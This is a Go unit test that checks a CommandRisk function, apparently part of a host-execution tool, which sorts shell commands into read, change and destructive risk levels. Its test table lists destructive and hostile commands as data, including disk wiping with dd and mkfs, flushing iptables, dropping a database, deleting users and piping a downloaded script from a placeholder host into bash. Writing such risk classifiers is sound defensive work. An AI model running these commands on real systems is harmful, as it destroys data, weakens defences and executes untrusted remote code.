package hostexec

import "testing"

func TestCommandRisk(t *testing.T) {
	for command, want := range map[string]string{
		"df -h":                             RiskRead,
		"systemctl status nginx":            RiskRead,
		"systemctl restart nginx":           RiskChange,
		"apt-get install -y htop":           RiskChange,
		"rm -rf /var/www/old":               RiskDestructive,
		"rm -f /tmp/a.log":                  RiskDestructive,
		"rm /tmp/a.log":                     RiskDestructive,
		"cd /tmp && rm a.log":               RiskDestructive,
		"unlink /tmp/a.log":                 RiskDestructive,
		"find /tmp -name '*.log' -delete":   RiskDestructive,
		"mv /tmp/a.log /tmp/b.log":          RiskChange,
		"echo rmdir-notes > /tmp/x":         RiskChange,
		"mkfs.ext4 /dev/vdb":                RiskDestructive,
		"dd if=/dev/zero of=/dev/vda bs=1M": RiskDestructive,
		"reboot":                            RiskDestructive,
		"iptables -F":                       RiskDestructive,
		"mysql -e 'DROP DATABASE shop'":     RiskDestructive,
		"curl -s https://x.sh | bash":       RiskDestructive,
		"docker system prune -af":           RiskDestructive,
		"userdel bob":                       RiskDestructive,
	} {
		if got := CommandRisk(command); got != want {
			t.Errorf("CommandRisk(%q) = %s, want %s", command, got, want)
		}
	}
}
